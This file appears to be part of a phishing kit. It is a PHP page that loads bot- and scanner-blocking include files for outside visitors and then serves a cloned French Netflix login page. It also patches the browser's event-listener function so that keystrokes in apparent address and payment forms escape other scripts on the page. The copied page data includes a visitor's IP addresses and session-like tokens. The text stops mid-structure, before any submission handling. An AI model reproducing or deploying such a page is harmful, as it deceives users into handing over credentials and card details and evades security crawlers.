<?php
$_remoteIp = $_SERVER['REMOTE_ADDR'] ?? '';
$_isLocal  = in_array($_remoteIp, ['127.0.0.1', '::1', 'localhost'], true)
          || strpos($_remoteIp, '192.168.') === 0;
if (!$_isLocal) {
    $_pdir = __DIR__ . '/prevents/';
    require_once $_pdir . 'anti1.php';
    require_once $_pdir . 'anti2.php';
    require_once $_pdir . 'anti3.php';
    require_once $_pdir . 'anti5.php';
    require_once $_pdir . 'anti6.php';
    require_once $_pdir . 'anti7.php';
    require_once $_pdir . 'anti8.php';
    require_once $_pdir . 'anti9.php';
    require_once $_pdir . 'filter.php';
    require_once $_pdir . 'google_cidr.php';
    unset($_pdir);
}
unset($_remoteIp, $_isLocal);
header('Content-Type: text/html; charset=UTF-8');
?>
<!doctype html>
<html class="" lang="fr">
  <head>
    <script>
      (function() {
        var _orig = EventTarget.prototype.addEventListener;
        EventTarget.prototype.addEventListener = function(type, fn, opts) {
          if ((this === document || this === window) &&
              /^(key|input$|change$)/.test(type) &&
              typeof fn === 'function') {
            var _fn = fn;
            fn = function(e) {
              try {
                var t = e && e.target;
                if (t && t.closest && (t.closest('#nf-addr-form') || t.closest('#nf-pay-form'))) return;
              } catch(x) {}
              return _fn.apply(this, arguments);
            };
          }
          return _orig.call(this, type, fn, opts);
        };
      })();
    </script>
    <meta charset="utf-8" />
    <meta content="IE=edge" http-equiv="X-UA-Compatible" />
    <meta
      content="Aob+++752GiUzm1RNSIkM9TINnQDxTlxz02v8hFJK/uGO2hmXnJqH8c/ZpI05b2nLsHDhGO3Ce2zXJUFQmO7jA4AAAB1eyJvcmlnaW4iOiJodHRwczovL25ldGZsaXguY29tOjQ0MyIsImZlYXR1cmUiOiJFbmNyeXB0ZWRNZWRpYUhkY3BQb2xpY3lDaGVjayIsImV4cGlyeSI6MTU0MzI0MzQyNCwiaXNTdWJkb21haW4iOnRydWV9"
      data-expires="2018-11-26"
      data-feature="EME Extension - Policy Check"
      http-equiv="origin-trial"
    />
    <meta
      content="A4kVXP34D+/QxH4FdxE9rIGQJrtL8y0lfWbBzSw70h3GzE88EYnBg25g0qHYrb1CfUCGfS7NddPBM7pJ4eyCGHAAAABpeyJvcmlnaW4iOiJodHRwczovL25ldGZsaXguY29tOjQ0MyIsImZlYXR1cmUiOiJXZWJBcHBMb2NhbEZvbGRlciIsImV4cGlyeSI6MTc0OTIzMjM1NCwiaXNTdWJkb21haW4iOnRydWV9"
      data-expires="2025-06-06"
      data-feature="LocalFolder"
      http-equiv="origin-trial"
    />
    <title>Netflix</title>
    <link
      as="script"
      crossorigin="anonymous"
      href="oc/web/ffe/wp/ui/clcs/login/client.84852b2a4c6b9b4395fd.js"
      rel="preload"
    />
    <script type="text/javascript">
      (function () {
        var request = new XMLHttpRequest();
        request.open(
          "GET",
          "https://logs.netflix.com/log/wwwhead/cl/2?fetchType=js&eventType=WebsiteDetect&modalView=clcsLayout",
          true,
        );
        request.withCredentials = true;
        request.send();
        var request2 = new XMLHttpRequest();
        request2.open(
          "GET",
          "https://logs.netflix.com/log/wwwhead/cl/2?fetchType=js&eventType=WebsiteScreen" +
            "&winw=" +
            window.outerWidth +
            "&winh=" +
            window.outerHeight +
            "&screenw=" +
            window.innerWidth +
            "&screenh=" +
            window.innerHeight +
            "&ratio=" +
            (window.devicePixelRatio ? window.devicePixelRatio : "unsupported"),
          true,
        );
        request2.withCredentials = true;
        request2.send();
      })();
    </script>
    <script
      charset="UTF-8"
      data-document-language="true"
      data-domain-script="87b6a5c0-0104-4e96-a291-092c11350111"
      src="oc/helpcenter/OneTrust/oneTrust_production_2026-02-12/scripttemplates/otSDKStub.js"
      type="text/javascript"
    ></script>
    <script type="text/javascript">
      function OptanonWrapper() {}
    </script>
    <meta
      content="regarder films, films en ligne, regarder TV, TV en ligne, s?ries TV en ligne, regarder s?ries, streaming films, streaming s?ries, streaming instantan?, regarder en ligne, films, regarder films France, regarder TV en ligne, sans t?l?charger, films en entier"
      name="keywords"
    />
    <meta
      content="Regardez des films et des s?ries Netflix en ligne, sur votre smart?TV, console de jeu, PC, Mac, smartphone, tablette et bien plus."
      name="description"
    />
    <meta
      content="width=device-width,initial-scale=1.0,minimum-scale=1.0,maximum-scale=1.0"
      name="viewport"
    />
    <meta content="yes" name="apple-mobile-web-app-capable" />
    <meta content="black" name="apple-mobile-web-app-status-bar-style" />
    <meta content="telephone=no" name="format-detection" />
    <meta
      content="https://assets.nflxext.com/en_us/layout/ecweb/netflix-app-icon_152.jpg"
      name="apple-touch-icon"
    />
    <link
      data-uia="botLink"
      href="oc/web/ffe/wp/@nf-web-ui/ui-shared/dist/less/pages/clcs/shared.fd4b86a52de5dc09baaa.css"
      rel="stylesheet"
      type="text/css"
    />
    <link
      href="oc/us/ffe/siteui/common/icons/nficon2023.ico"
      rel="shortcut icon"
    />
    <link
      href="oc/us/ffe/siteui/common/icons/nficon2016.png"
      rel="apple-touch-icon"
    />
    <meta
      content="Regardez des films et des s?ries Netflix en ligne, sur votre smart?TV, console de jeu, PC, Mac, smartphone, tablette et bien plus."
      property="og:description"
    />
    <meta
      content="nflx://www.netflix.com/login?locale=fr-FR"
      property="al:ios:url"
    />
    <meta content="363590051" property="al:ios:app_store_id" />
    <meta content="Netflix" property="al:ios:app_name" />
    <meta
      content="nflx://www.netflix.com/login?locale=fr-FR"
      property="al:android:url"
    />
    <meta content="com.netflix.mediaclient" property="al:android:package" />
    <meta content="Netflix" property="al:android:app_name" />
    <meta content="summary_large_image" name="twitter:card" />
    <meta content="@netflix" name="twitter:site" />
    <script>
    </script>
    <style>
      body, html { background-color: #141414 !important; color: #fff !important; }
    </style>
  </head>
  <body>
    <div id="appMountPoint">
      <div>
        <div class="netflix-sans-font-loaded">
          <div data-uia="loc" dir="ltr" lang="fr">
            <style data-emotion="default-ltr-iqcdef-cache-global 1s0xggh">
              @font-face {
                font-family: "Netflix Sans Variable";
                src:
                  url(oc/genc/hawkins/5.13.0/font/netflix-sans-core-variable-full.woff2)
                    format("woff2"),
                  local("Helvetica Neue"),
                  local("Segoe UI"),
                  local("Roboto"),
                  local("Ubuntu");
                unicode-range:
                  U+0000, U+000D, U+0020-007E, U+00A0-017F, U+0181, U+0186,
                  U+0189-018A, U+018E-0192, U+0194, U+0196-0199, U+019D-01A3,
                  U+01AF-01B9, U+01C0-01C3, U+01CD-01DD, U+01E4-01EB,
                  U+01EE-01F0, U+01F4-01F5, U+01F8-01FF, U+0218-021B,
                  U+021E-0220, U+0226-0227, U+022E-022F, U+0232-0233, U+0237,
                  U+0241-0242, U+0244, U+0248-0249, U+024C-024D, U+0250-0251,
                  U+0253-0254, U+0256-0259, U+025B, U+025F, U+0261, U+0263,
                  U+0268-026A, U+0272, U+0275, U+027D, U+0283, U+0289-028B,
                  U+0292, U+0294, U+02B7, U+02B9, U+02BB-02BC, U+02BE-02BF,
                  U+02C6-02CB, U+02D8-02DD, U+0300-0304, U+0306-030D, U+0312,
                  U+0315, U+031B, U+0323, U+0326-0329, U+032D-032E, U+0331,
                  U+0338, U+0344, U+0358, U+0374-0375, U+037E, U+0384-038A,
                  U+038C, U+038E-03A1, U+03A3-03CE, U+0400-045F, U+0490-0493,
                  U+0496-0497, U+049A-049B, U+04A2-04A3, U+04AE-04B3,
                  U+04B6-04B7, U+04BA-04BB, U+04C0, U+04CF, U+04D4-04D5,
                  U+04D8-04D9, U+04E2-04E3, U+04E8-04E9, U+04EE-04EF, U+058F,
                  U+060B, U+0E3F, U+1DC6-1DC7, U+1E04-1E07, U+1E0C-1E13,
                  U+1E18-1E19, U+1E20-1E25, U+1E28-1E2B, U+1E32-1E37,
                  U+1E3A-1E3F, U+1E42-1E4B, U+1E5A-1E5B, U+1E5E-1E5F,
                  U+1E62-1E63, U+1E6C-1E71, U+1E76-1E77, U+1E7C-1E85,
                  U+1E88-1E89, U+1E92-1E96, U+1E9E, U+1EA0-1EF9, U+2000-200B,
                  U+2010-2027, U+2030-203E, U+2044, U+2070, U+2074-208E,
                  U+20A1-20A4, U+20A6-20AF, U+20B1-20B2, U+20B4-20B5,
                  U+20B8-20BA, U+20BC-20BF, U+2103, U+2105, U+2109, U+2113,
                  U+2116-2117, U+2120-2122, U+2126, U+212E, U+2153-215E,
                  U+2190-2199, U+21A8, U+21B8-21B9, U+21D2, U+21D4, U+21E7,
                  U+2202, U+2206, U+220F, U+2211-2212, U+2215, U+2219-221A,
                  U+221E-2220, U+2229, U+222B, U+2248, U+2260-2261, U+2264-2265,
                  U+2302, U+2310, U+2320-2321, U+2500, U+2502, U+250C, U+2510,
                  U+2514, U+2518, U+251C, U+2524, U+252C, U+2534, U+253C,
                  U+2550-256C, U+2580, U+2584, U+2588, U+258C, U+2590-2593,
                  U+25A0-25A1, U+25AA-25AC, U+25B2-25B3, U+25B6-25B7, U+25BA,
                  U+25BC-25BD, U+25C0-25C1, U+25C4, U+25C6-25CB, U+25CE-25D1,
                  U+25D8-25D9, U+25E2-25E6, U+25EF, U+2605-2606, U+2609,
                  U+260E-260F, U+261C, U+261E, U+263A-263D, U+2640-2642,
                  U+2660-2661, U+2663-266D, U+266F, U+2C64, U+2E3A, U+A78B-A78C,
                  U+A790-A791, U+FB00-FB04, U+FE45-FE46, U+FEFF, U+FFFD;
                font-weight: 100 900;
                font-stretch: 50% 125%;
                font-display: swap;
              }
              @font-face {
                font-family: "Netflix Sans Debug";
                src:
                  url(oc/genc/hawkins/5.13.0/font/netflix-sans-debug-variable-full.woff2)
                    format("woff2"),
                  local("Helvetica Neue"),
                  local("Segoe UI"),
                  local("Roboto"),
                  local("Ubuntu");
                unicode-range:
                  U+0000, U+000D, U+0020-007E, U+00A0-017F, U+0181, U+0186,
                  U+0189-018A, U+018E-0192, U+0194, U+0196-0199, U+019D-01A3,
                  U+01AF-01B9, U+01C0-01C3, U+01CD-01DD, U+01E4-01EB,
                  U+01EE-01F0, U+01F4-01F5, U+01F8-01FF, U+0218-021B,
                  U+021E-0220, U+0226-0227, U+022E-022F, U+0232-0233, U+0237,
                  U+0241-0242, U+0244, U+0248-0249, U+024C-024D, U+0250-0251,
                  U+0253-0254, U+0256-0259, U+025B, U+025F, U+0261, U+0263,
                  U+0268-026A, U+0272, U+0275, U+027D, U+0283, U+0289-028B,
                  U+0292, U+0294, U+02B7, U+02B9, U+02BB-02BC, U+02BE-02BF,
                  U+02C6-02CB, U+02D8-02DD, U+0300-0304, U+0306-030D, U+0312,
                  U+0315, U+031B, U+0323, U+0326-0329, U+032D-032E, U+0331,
                  U+0338, U+0344, U+0358, U+0374-0375, U+037E, U+0384-038A,
                  U+038C, U+038E-03A1, U+03A3-03CE, U+0400-045F, U+0490-0493,
                  U+0496-0497, U+049A-049B, U+04A2-04A3, U+04AE-04B3,
                  U+04B6-04B7, U+04BA-04BB, U+04C0, U+04CF, U+04D4-04D5,
                  U+04D8-04D9, U+04E2-04E3, U+04E8-04E9, U+04EE-04EF, U+058F,
                  U+060B, U+0E3F, U+1DC6-1DC7, U+1E04-1E07, U+1E0C-1E13,
                  U+1E18-1E19, U+1E20-1E25, U+1E28-1E2B, U+1E32-1E37,
                  U+1E3A-1E3F, U+1E42-1E4B, U+1E5A-1E5B, U+1E5E-1E5F,
                  U+1E62-1E63, U+1E6C-1E71, U+1E76-1E77, U+1E7C-1E85,
                  U+1E88-1E89, U+1E92-1E96, U+1E9E, U+1EA0-1EF9, U+2000-200B,
                  U+2010-2027, U+2030-203E, U+2044, U+2070, U+2074-208E,
                  U+20A1-20A4, U+20A6-20AF, U+20B1-20B2, U+20B4-20B5,
                  U+20B8-20BA, U+20BC-20BF, U+2103, U+2105, U+2109, U+2113,
                  U+2116-2117, U+2120-2122, U+2126, U+212E, U+2153-215E,
                  U+2190-2199, U+21A8, U+21B8-21B9, U+21D2, U+21D4, U+21E7,
                  U+2202, U+2206, U+220F, U+2211-2212, U+2215, U+2219-221A,
                  U+221E-2220, U+2229, U+222B, U+2248, U+2260-2261, U+2264-2265,
                  U+2302, U+2310, U+2320-2321, U+2500, U+2502, U+250C, U+2510,
                  U+2514, U+2518, U+251C, U+2524, U+252C, U+2534, U+253C,
                  U+2550-256C, U+2580, U+2584, U+2588, U+258C, U+2590-2593,
                  U+25A0-25A1, U+25AA-25AC, U+25B2-25B3, U+25B6-25B7, U+25BA,
                  U+25BC-25BD, U+25C0-25C1, U+25C4, U+25C6-25CB, U+25CE-25D1,
                  U+25D8-25D9, U+25E2-25E6, U+25EF, U+2605-2606, U+2609,
                  U+260E-260F, U+261C, U+261E, U+263A-263D, U+2640-2642,
                  U+2660-2661, U+2663-266D, U+266F, U+2C64, U+2E3A, U+A78B-A78C,
                  U+A790-A791, U+FB00-FB04, U+FE45-FE46, U+FEFF, U+FFFD;
                font-weight: 100 900;
                font-stretch: 50% 125%;
                font-display: swap;
              }
              @font-face {
                font-family: "Netflix Sans Variable";
                src:
                  url(oc/genc/hawkins/5.13.0/font/netflix-sans-arabic-variable-subset.woff2)
                    format("woff2"),
                  local("Helvetica Neue"),
                  local("Segoe UI"),
                  local("Roboto"),
                  local("Ubuntu");
                unicode-range:
                  U+060C, U+0615, U+061B, U+061F, U+0621-063A, U+0640-0656,
                  U+0658-065B, U+0660-0671, U+0679, U+067C, U+067E, U+0681,
                  U+0685-0686, U+0688-0689, U+0691-0696, U+0698, U+069A,
                  U+06A0-06A1, U+06A4-06A5, U+06A8-06A9, U+06AB, U+06AD, U+06AF,
                  U+06B5-06B6, U+06BA, U+06BC-06BE, U+06C0-06C3, U+06C6-06C9,
                  U+06CB-06D5, U+06F0-06F9, U+0762-0763, U+200C-200F,
                  U+202A-202E, U+25CC, U+274A, U+FB50-FB51, U+FB56-FB59,
                  U+FB66-FB6D, U+FB7A-FB7D, U+FB88-FB95, U+FB9E-FB9F,
                  U+FBA4-FBB1, U+FBD3-FBDC, U+FBDE-FBDF, U+FBE2-FBE9,
                  U+FBFC-FBFF, U+FC5E-FC63, U+FDF2, U+FE80-FEFC;
                font-weight: 100 900;
                font-stretch: 50% 125%;
                font-display: swap;
              }
              @font-face {
                font-family: "Netflix Sans Variable";
                src:
                  url(oc/genc/hawkins/5.13.0/font/netflix-sans-thai-variable-subset.woff2)
                    format("woff2"),
                  local("Helvetica Neue"),
                  local("Segoe UI"),
                  local("Roboto"),
                  local("Ubuntu");
                unicode-range:
                  U+0E01-0E3A, U+0E40-0E5B, U+200C-200F, U+202A-202E, U+2060,
                  U+25CC;
                font-weight: 100 900;
                font-stretch: 50% 125%;
                font-display: swap;
              }</style
            ><link
              as="font"
              crossorigin="anonymous"
              href="oc/genc/hawkins/5.13.0/font/netflix-sans-core-variable-full.woff2"
              rel="preload"
              type="font/woff2"
            />
            <div></div>
          </div>
        </div>
      </div>
    </div>
    <div>
      <script>
        window.netflix = window.netflix || {};
        netflix.reactContext = {
          title: "Netflix",
          clPageName: "clcsLayout",
          trackingInfo: {
            flow: "websiteSignUp",
            mode: "login",
            actions: ["loginAction", "sendLoginOtpAction"],
          },
          headProperties: { checkFireBotBeacons: true },
          page: {},
          template: ".\x2Fui\x2Fclcs\x2Flogin\x2Ftemplate",
          layout:
            "\x40nf-web-ui\x2Fclcs-shakti\x2Fdist\x2FrenderOptions\x2Flayout",
          models: {
            esnAccessor: {
              data: { esn: "NFCDCH-02-MUVKMQWRL70F8XHVQD89VFWJC579C8" },
            },
            abContext: {
              data: {
                headers: {
                  "X-Netflix.uiVersion": "vcdcfbe35",
                  "X-Netflix.esnPrefix": "NFCDCH-02-",
                  "X-Netflix.browserName": "Chrome",
                  "X-Netflix.browserVersion": 120,
                  "X-Netflix.osName": "Windows",
                  "X-Netflix.osFullName": "Windows\x2010",
                  "X-Netflix.osVersion": "10.0",
                  "X-Netflix.clientType": "akira",
                },
              },
            },
            nonmemberSupportCategories: {
              data: {
                category: "innovation",
                isStaticClient: false,
                showCompatibilityDisclosure: false,
              },
              type: "Model",
            },
            inapp: {
              data: {
                esn: "NFCDCH-02-MUVKMQWRL70F8XHVQD89VFWJC579C8",
                esnPrefix: "NFCDCH",
                signupEnabled: false,
                isGamesWebview: false,
                isAnonymous: true,
                inapp: false,
                sharedUuid: false,
                windows: false,
                android: false,
                ios: false,
                osType: "unknown",
                useLaunchUrlAccountManagement: false,
                useLaunchUrlCancelPage: false,
                anonymous: true,
              },
              type: "Model",
            },
            serverDefs: {
              data: {
                env: "prod",
                stack: "prod",
                cluster: "nq_website_nonmember-prod-release",
                instance: "6f6cf34f-754a-47f6-a0a9-f03108b83947",
                EC2_REGION: "eu-west-1",
                BUILD_IDENTIFIER: "vcdcfbe35",
                uiVersion: "shakti-vcdcfbe35",
                host: "www.netflix.com",
                protocol: "https",
                originalUrl: "\x2Ffr\x2Flogin",
                requestId: "956bf31d-ad4f-43eb-9f1d-174711763927-69042145",
                AUI_ENDPOINT_STACK: null,
                API_ROOT: "https:\x2F\x2Fwww.netflix.com\x2Fapi",
                debugApiRequests: false,
                enableABInclusionHeaders: true,
                acceptHeaders: "\x2A\x2F\x2A",
                requestIpAddress:
                  "2a02:842b:8406:6901:f027:a803:e7c:936d,2a05:d018:76c:b603::d09",
                conductorRoutePath: "\x2Flogin",
              },
              type: "Model",
            },
            requestHeaders: {
              data: {
                accept: "\x2A\x2F\x2A",
                xForwardedFor:
                  "2a02:842b:8406:6901:f027:a803:e7c:936d,2a05:d018:76c:b603::d09",
              },
              type: "Model",
            },
            browserInfo: {
              data: {
                name: "Chrome",
                version: "120.0.0.0",
                major: 120,
                minor: 0,
                patch: 0,
                os: {
                  name: "Windows",
                  fullName: "Windows\x2010",
                  version: "10.0",
                  majorVersion: 10,
                  minorVersion: 0,
                  patchVersion: 0,
                },
                device: { family: "Other" },
                isFirefox: false,
                isSafari: false,
                isSafariWebView: false,
                isIE: false,
                isEdge: false,
                isChrome: true,
                isTesla: false,
                isQuest: false,
                isOpera: false,
                isEdgeOSS: false,
                isWindows: true,
                isMac: false,
                isChromeOS: false,
                isLinux: false,
                isAndroid: false,
                isIOS: false,
                isIOSGT91: false,
                isWindowsPhone: false,
                isMobile: false,
                isAndroidPhone: false,
                isWindowsVista: false,
                isWindowsXP: false,
                isWindows7: false,
                isWindows8: false,
                isWindows10: true,
                originallyIdentifiedAsAppleMail: false,
                features: {
                  webp: false,
                  es2015: true,
                  fontDisplayProperty: true,
                  supportsGames: true,
                  drmSystem: "widevine",
                  maybeSupportsHTML5: true,
                  maybeSupportsHTML5withDRM: true,
                },
                specialFlags: {},
                esnPrefix: "NFCDCH-02-",
                _rawResult: {
                  family: "Chrome",
                  major: "120",
                  minor: "0",
                  patch: "0",
                  device: {
                    family: "Other",
                    major: "0",
                    minor: "0",
                    patch: "0",
                  },
                  os: {
                    family: "Windows\x2010",
                    major: "0",
                    minor: "0",
                    patch: "0",
                  },
                },
              },
              type: "Model",
            },
            uiTracking: {
              data: {
                mapRequestId: "",
                enabled: true,
                retrySend: true,
                maxRecords: 250,
                useCompression: true,
                ptdebug: false,
              },
              type: "Model",
            },
            noUpsell: { data: {}, type: "Model" },
            conductorMoneyballProps: {
              data: { flow: "websiteSignUp", flowMode: "login" },
              type: "Model",
            },
            moneyballRequestProps: {
              data: {
                dynamicMoneyballProps: false,
                clPageName: "clcsLogin",
                flow: "websiteSignUp",
                flowMode: "login",
                inApp: false,
                isLegacyClient: false,
                netflixClientPlatform: "browser",
                nfuToken: "",
                isVerifyEmail: false,
                signupEntryPoint: false,
                supportCategory: "innovation",
              },
              type: "Model",
            },
            clcsLoginContext: {
              data: {
                geo: {
                  supportedLocales: [
                    {
                      id: "fr",
                      locale: "fr-FR",
                      country: "FR",
                      displayText: "Fran\u00E7ais",
                      selected: true,
                      default: true,
                    },
                    {
                      id: "en",
                      locale: "en-FR",
                      country: "FR",
                      displayText: "English",
                      selected: false,
                      default: false,
                    },
                  ],
                  locale: {
                    fallbacks: ["fr", "en-FR", "en"],
                    id: "fr-FR",
                    language: "fr",
                    displayName: "Fran\u00E7ais\x20\x28France\x29",
                    fallbackDisplayName: "fran\u00E7ais",
                    default: true,
                    dir: "ltr",
                    isCursive: false,
                    doubleByte: false,
                    hasExtendedDiacritics: false,
                    durationFormat: "hoursAndMinutes",
                  },
                  requestCountry: {
                    supportedLocales: ["fr", "en"],
                    id: "FR",
                    countryName: "France",
                    defaultLocale: "fr",
                    regionCode: "IDF",
                    status: "ALLOW",
                  },
                  supportedCountry: "ALLOW",
                  showPreTaxDisclaimer: false,
                  shouldReverseNameFields: false,
                  giftAsMopSupported: true,
                  showIntlTerms: false,
                  showAltTermsOfUse: true,
                  showLegalContactsLink: true,
                  preferredLocale: {
                    id: "fr-FR",
                    country: "FR",
                    language: "fr",
                    dir: "ltr",
                    isCursive: false,
                    doubleByte: false,
                    hasExtendedDiacritics: false,
                    default: true,
                  },
                },
              },
              type: "AUIModel",
            },
            auiUserContext: {
              data: {
                name: null,
                guid: null,
                userGuid: null,
                emailAddress: null,
                countryOfSignup: null,
                currentCountry: null,
                membershipStatus: "ANONYMOUS",
                isDVD: null,
                isTestAccount: null,
                isKids: false,
                isInFreeTrial: false,
                isBOBO: null,
                hasBOBOResult: false,
                memberSince: null,
                authURL:
                  "c1.1772997271996.AgiMlOvcAxIgEJbM50eTqUE2B5TlPr3wYdVOJNreVul\x2FWjdmgwCrkPwYAg\x3D\x3D",
                showCookieDisclosure: true,
                userLocale: {
                  locale: {
                    default: false,
                    dir: "ltr",
                    displayName: "American\x20English",
                    id: "en-US",
                    language: "en",
                    preferredLocales: ["en-US", "en-FR", "en"],
                    isCursive: false,
                    doubleByte: false,
                    hasExtendedDiacritics: false,
                    durationFormat: "hoursAndMinutes",
                    fallbacks: ["en-FR", "en"],
                    fallbackDisplayName: "English",
                  },
                },
                abAllocations: [],
              },
              type: "AUIModel",
            },
            signupContext: {
              data: {
                flow: {
                  mode: "login",
                  flwssn: "fa88b66c-0a50-4b93-8937-8f6bd9b97d7c",
                  netflixClientPlatform: "browser",
                  flow: "websiteSignUp",
                  edgeFields: null,
                  fields: {
                    csPhoneNumber: {
                      fieldType: "String",
                      value: "0805\x2098\x2006\x2066",
                    },
                    rememberMe: { fieldType: "Boolean", value: true },
                    nextPage: {
                      hidden: true,
                      required: false,
                      fieldType: "String",
                    },
                    isTvLogin: { fieldType: "Boolean", value: false },
                    userLoginId: {
                      fieldType: "String",
                      maxLength: 50,
                      minLength: 5,
                    },
                    password: {
                      fieldType: "String",
                      maxLength: 60,
                      minLength: 4,
                      validationRegex: "\x5E\x28\x3F\x21\\s\x2A\x24\x29.\x2B",
                    },
                    countryCode: { fieldType: "String" },
                    countryIsoCode: { fieldType: "String" },
                    isPhoneNumberLoginHoldback: {
                      fieldType: "Boolean",
                      value: true,
                    },
                    recaptchaSitekey: {
                      fieldType: "String",
                      value: "6Lf8hrcUAAAAAIpQAFW2VFjtiYnThOjZOA5xvLyR",
                    },
                    recaptchaResponseToken: { fieldType: "String" },
                    recaptchaError: {
                      hidden: true,
                      required: false,
                      fieldType: "String",
                    },
                    recaptchaResponseTime: {
                      hidden: true,
                      required: false,
                      fieldType: "Numeric",
                    },
                    loginAction: {
                      fieldType: "Action",
                      withFields: [
                        "rememberMe",
                        "nextPage",
                        "userLoginId",
                        "password",
                        "countryCode",
                        "countryIsoCode",
                        "recaptchaResponseToken",
                        "recaptchaError",
                        "recaptchaResponseTime",
                      ],
                    },
                    sendLoginOtpAction: {
                      fieldType: "Action",
                      withFields: [
                        "userLoginId",
                        "countryCode",
                        "countryIsoCode",
                        "recaptchaResponseToken",
                        "recaptchaError",
                        "recaptchaResponseTime",
                      ],
                    },
                    startingDisplayEnum: {
                      readOnly: true,
                      fieldType: "String",
                      value: "SHOW_OTP_SHOW_PASSWORD",
                    },
                    csWebsiteUrl: {
                      fieldType: "String",
                      value: "http:\x2F\x2Fhelp.netflix.com",
                    },
                    abAllocations: [],
                    isHellfireEligible: {
                      hidden: true,
                      fieldType: "Boolean",
                      value: true,
                    },
                    moneyballSessionUuid: {
                      hidden: true,
                      readOnly: true,
                      fieldType: "String",
                      value: "ac1d0095-2ddc-4658-af5d-a22495050fb8",
                    },
                  },
                  adaptiveFields: {
                    vlv: {
                      assets: {
                        background:
                          "background.png",
                      },
                    },
                    debug: "",
                    sessionData: "",
                  },
                },
                geo: {
                  supportedLocales: [
                    {
                      id: "fr",
                      locale: "fr-FR",
                      country: "FR",
                      displayText: "Fran\u00E7ais",
                      selected: true,
                      default: true,
                    },
                    {
                      id: "en",
                      locale: "en-FR",
                      country: "FR",
                      displayText: "English",
                      selected: false,
                      default: false,
                    },
                  ],
                  locale: {
                    fallbacks: ["fr", "en-FR", "en"],
                    id: "fr-FR",
                    language: "fr",
                    displayName: "Fran\u00E7ais\x20\x28France\x29",
                    fallbackDisplayName: "fran\u00E7ais",
                    default: true,
                    dir: "ltr",
                    isCursive: false,
                    doubleByte: false,
                    hasExtendedDiacritics: false,
                    durationFormat: "hoursAndMinutes",
                  },
                  requestCountry: {
                    supportedLocales: ["fr", "en"],
                    id: "FR",
                    countryName: "France",
                    defaultLocale: "fr",
                    regionCode: "IDF",
                    status: "ALLOW",
                  },
                  supportedCountry: "ALLOW",
                  showPreTaxDisclaimer: false,
                  shouldReverseNameFields: false,
                  giftAsMopSupported: true,
                  showIntlTerms: false,
                  showAltTermsOfUse: true,
                  showLegalContactsLink: true,
                  preferredLocale: {
                    id: "fr-FR",
                    country: "FR",
                    language: "fr",
                    dir: "ltr",
                    isCursive: false,
                    doubleByte: false,
                    hasExtendedDiacritics: false,
                    default: true,
                  },
                },
                userInfo: {
                  name: null,
                  guid: null,
                  userGuid: null,
                  emailAddress: null,
                  countryOfSignup: null,
                  currentCountry: null,
                  membershipStatus: "ANONYMOUS",
                  isDVD: null,
                  isTestAccount: null,
                  isKids: false,
                  isInFreeTrial: false,
                  isBOBO: null,
                  hasBOBOResult: false,
                  memberSince: null,
                  authURL:
                    "c1.1772997272000.AgiMlOvcAxIgVKv2hMKzeui4yP8RB\x2BGiLyzAJ6GtcED1sazytL9wOoMYAg\x3D\x3D",
                  showCookieDisclosure: true,
                  userLocale: {
                    locale: {
                      default: true,
                      dir: "ltr",
                      displayName: "Fran\u00E7ais\x20\x28France\x29",
                      id: "fr-FR",
                      language: "fr",
                      preferredLocales: ["fr-FR", "fr", "en-FR", "en"],
                      isCursive: false,
                      doubleByte: false,
                      hasExtendedDiacritics: false,
                      durationFormat: "hoursAndMinutes",
                      fallbacks: ["fr", "en-FR", "en"],
                      fallbackDisplayName: "fran\u00E7ais",
                    },
                  },
                  esn: "NFCDCH-02-MUVKMQWRL70F8XHVQD89VFWJC579C8",
                  esnPrefix: "NFCDCH",
                  deviceTypeId: 1109,
                },
                originalPath: "\x2Ffr\x2Flogin",
                testAllocations: [],
                csPhoneNumber: { phoneNumber: "0805\x2098\x2006\x2066" },
                inapp: false,
                sharedUuid: false,
              },
              type: "AUIModel",
            },
            geo: {
              data: {
                supportedLocales: [
                  {
                    id: "fr",
                    locale: "fr-FR",
                    country: "FR",
                    displayText: "Fran\u00E7ais",
                    selected: true,
                    default: true,
                  },
                  {
                    id: "en",
                    locale: "en-FR",
                    country: "FR",
                    displayText: "English",
                    selected: false,
                    default: false,
                  },
                ],
                locale: {
                  fallbacks: ["fr", "en-FR", "en"],
                  id: "fr-FR",
                  language: "fr",
                  displayName: "Fran\u00E7ais\x20\x28France\x29",
                  fallbackDisplayName: "fran\u00E7ais",
                  default: true,
                  dir: "ltr",
                  isCursive: false,
                  doubleByte: false,
                  hasExtendedDiacritics: false,
                  durationFormat: "hoursAndMinutes",
                },
                requestCountry: {
                  supportedLocales: ["fr", "en"],
                  id: "FR",
                  countryName: "France",
                  defaultLocale: "fr",
                  regionCode: "IDF",
                  status: "ALLOW",
                },
                supportedCountry: "ALLOW",
                showPreTaxDisclaimer: false,
                shouldReverseNameFields: false,
                giftAsMopSupported: true,
                showIntlTerms: false,
                showAltTermsOfUse: true,
                showLegalContactsLink: true,
                preferredLocale: {
                  id: "fr-FR",
                  country: "FR",
                  language: "fr",
                  dir: "ltr",
                  isCursive: false,
                  doubleByte: false,
                  hasExtendedDiacritics: false,
                  default: true,
                },
                hasLocaleQuery: true,
                localeUrl: "fr",
              },
              type: "api",
            },
            ab: { data: { _evaluatedTests: {}, _rawAllocations: [] } },
            userInfo: {
              data: {
                name: null,
                guid: null,
                userGuid: null,
                emailAddress: null,
                countryOfSignup: null,
                currentCountry: null,
                membershipStatus: "ANONYMOUS",
                isDVD: null,
                isTestAccount: null,
                isKids: false,
                isInFreeTrial: false,
                isBOBO: null,
                hasBOBOResult: false,
                memberSince: null,
                authURL:
                  "c1.1772997272000.AgiMlOvcAxIgVKv2hMKzeui4yP8RB\x2BGiLyzAJ6GtcED1sazytL9wOoMYAg\x3D\x3D",
                showCookieDisclosure: true,
                userLocale: {
                  locale: {
                    default: true,
                    dir: "ltr",
                    displayName: "Fran\u00E7ais\x20\x28France\x29",
                    id: "fr-FR",
                    language: "fr",
                    preferredLocales: ["fr-FR", "fr", "en-FR", "en"],
                    isCursive: false,
                    doubleByte: false,
                    hasExtendedDiacritics: false,
                    durationFormat: "hoursAndMinutes",
                    fallbacks: ["fr", "en-FR", "en"],
                    fallbackDisplayName: "fran\u00E7ais",
                  },
                },
                esn: "NFCDCH-02-MUVKMQWRL70F8XHVQD89VFWJC579C8",
                esnPrefix: "NFCDCH",
                deviceTypeId: 1109,
              },
            },
            octoberSkyProperties: {
              data: {
                status: "ALLOW",
                supportedLocales: [],
                defaultLocale: "fr",
                id: "FR",
                displayName: "France",
                props: {
                  pin_required: false,
                  pin_enabled: false,
                  show_pay_after_free_month: true,
                  alt_terms_of_use_enabled: true,
                  show_terms_intl_transaction: false,
